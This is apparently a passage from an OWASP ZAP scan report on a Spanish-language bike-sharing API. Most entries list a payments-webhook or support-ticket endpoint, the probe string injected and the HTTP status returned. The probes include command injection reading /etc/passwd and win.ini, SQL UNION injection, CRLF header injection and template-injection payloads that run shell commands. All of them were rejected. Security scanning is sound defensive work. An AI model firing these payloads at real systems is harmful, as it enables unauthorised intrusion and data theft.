  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("Set-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("UIeRIRQtlXnUkRJmMJoItpLjNDUCMplkrMtZTJVIntQhnvpdPbXeNrTcSrScFXtovEpOvRrnEuXbXfNGGmOnINAVEoyCLtKvjpyDwARlHTIDPpCjbjZbPsawAADXPpOedKwBMDFVnpBnfhOcrTLLAWOYgWYjJcUbDwmuvdgVgYgJykFowZtireacvLoSTNIRbapZVTAoJdvVBCELYkmcMvsjRVkgHmhcDaGjVceBrCcVolnEAuVtSSEOAmuaPUfdhFPYAYWXbHUXUpZuTHTsYMjGZtiMFhnvdVQuxmUmGPLDyKQAiUpQvHJRdTuymUsliXCovHdwASLqlFWFeHfOOXZeKAqCatoaybvWklyObgDkeQgivLcFOoPbrfIukyyhlRWDFyoUAhQKvifXicZEXixlalOdUtVABuWmlxCKPiucQRKPDKbytkPQOivvRdYEbCjfQlNkLRFDeyOOxUEfTfOgWfHnohOsIXTeJvfKBmGaThgTcRqcgTjGjiKqwbG)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("URL='http://4864458824003076012.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"+response.write(880,312*56,050)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any?\nSet-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any?\r\nSet-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any?\r\nSet-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any\nSet-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any\r\nSet-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any\r\nSet-cookie: Tamper=9ebdedac-92a7-4dad-8108-f66389f0a49c\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://\\4864458824003076012.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://4864458824003076012%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://4864458824003076012.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://4864458824003076012.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://\\4864458824003076012.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("response.write(880,312*56,050)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj 6572*8358 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj#set($x=6173*9531)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj#{2424*1655}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj${8182*6342}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj<%=3713*9374%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj<p th:text=\"${5898*3998}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{#8034*1403}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{5147*2451}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{@7247*6764}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{@math key=\"5790\" method=\"multiply\" operand=\"9167\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{1386*1294}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{30700|add:65540}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{=6543*7663}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{print \"4151\" \"7050\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago/
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/saludos
  * Node Name: `http://frontend/api/saludos ()({nombre})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/saludos/
  * Node Name: `http://frontend/api/saludos/ ()({nombre})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/cerrar-viaje
  * Node Name: `http://frontend/api/soporte/tickets/10/cerrar-viaje ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/cerrar-viaje
  * Node Name: `http://frontend/api/soporte/tickets/10/cerrar-viaje ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/cerrar-viaje/
  * Node Name: `http://frontend/api/soporte/tickets/10/cerrar-viaje/ ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/desbloquear
  * Node Name: `http://frontend/api/soporte/tickets/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/desbloquear
  * Node Name: `http://frontend/api/soporte/tickets/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/desbloquear/
  * Node Name: `http://frontend/api/soporte/tickets/10/desbloquear/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/confirmar
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/confirmar ()({referenciaPasarela,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/confirmar
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/confirmar ()({referenciaPasarela,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/confirmar/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/confirmar/ ()({referenciaPasarela,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/anular
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/anular
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/anular/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/anular/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/corregir
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/corregir ()({fechaFin,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/corregir
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/corregir ()({fechaFin,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/corregir/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/corregir/ ()({fechaFin,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones
  * Node Name: `http://frontend/api/suscripciones ()({membresiaId,cuponCodigo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/suscripciones
  * Node Name: `http://frontend/api/suscripciones ()({membresiaId,cuponCodigo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `409`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/
  * Node Name: `http://frontend/api/suscripciones/ ()({membresiaId,cuponCodigo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets
  * Node Name: `http://frontend/api/tickets ()({viajeId,categoria,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets
  * Node Name: `http://frontend/api/tickets ()({viajeId,categoria,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/
  * Node Name: `http://frontend/api/tickets/ ()({viajeId,categoria,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/sugerencia
  * Node Name: `http://frontend/api/tickets/10/sugerencia`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/sugerencia/
  * Node Name: `http://frontend/api/tickets/10/sugerencia/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
